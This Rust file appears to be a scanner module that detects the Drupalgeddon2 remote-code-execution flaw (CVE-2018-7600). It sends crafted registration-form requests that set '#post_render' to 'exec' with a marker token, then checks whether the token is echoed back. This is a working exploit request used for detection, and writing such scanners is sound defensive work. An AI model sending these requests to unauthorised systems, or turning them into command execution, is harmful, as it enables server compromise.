use crate::modules::{HttpFinding, HttpModule};
use regex::Regex;

pub fn module() -> HttpModule {
    let form_regex = Regex::new(
        r#"<input type="hidden" name="form_build_id" value="([^"]+)" />"#,
    )
    .unwrap();

    HttpModule {
        name: "http/cve_2018_7600",
        description: "Check for Drupalgeddon2 RCE (CVE-2018-7600)",
        scan: Box::new(move |client, endpoint| {
            let form_regex = form_regex.clone();
            Box::pin(async move {
                let token = "hkrVqOpUGxWqQCuA";

                // Step 1: POST crafted form data
                let url = format!(
                    "{}/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
                    endpoint
                );
                let form_data = [
                    ("form_id", "user_register_form"),
                    ("_drupal_ajax", "1"),
                    ("mail[#post_render][]", "exec"),
                    ("mail[#type]", "markup"),
                    ("mail[#markup]", token),
                ];
                let res = client.post(&url).form(&form_data).send().await?;

                if !res.status().is_success() {
                    return Ok(None);
                }

                let body = res.text().await?;

                // Step 2: Extract form_build_id
                let form_build_id = match form_regex.captures(&body) {
                    Some(captures) => captures[1].to_string(),
                    None => return Ok(None),
                };

                // Step 3: POST with extracted form_build_id
                let url2 = format!(
                    "{}/user/register?element_parents=timezone/timezone/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
                    endpoint
                );
                let form_data2 = [("form_build_id", form_build_id.as_str())];
                let res2 = client.post(&url2).form(&form_data2).send().await?;

                if !res2.status().is_success() {
                    return Ok(None);
                }

                // Step 4: Check if token appears in response
                let body2 = res2.text().await?;
                if body2.contains(token) {
                    return Ok(Some(HttpFinding::CveDrupalgeddon2(
                        endpoint.to_string(),
                    )));
                }

                Ok(None)
            })
        }),
    }
}
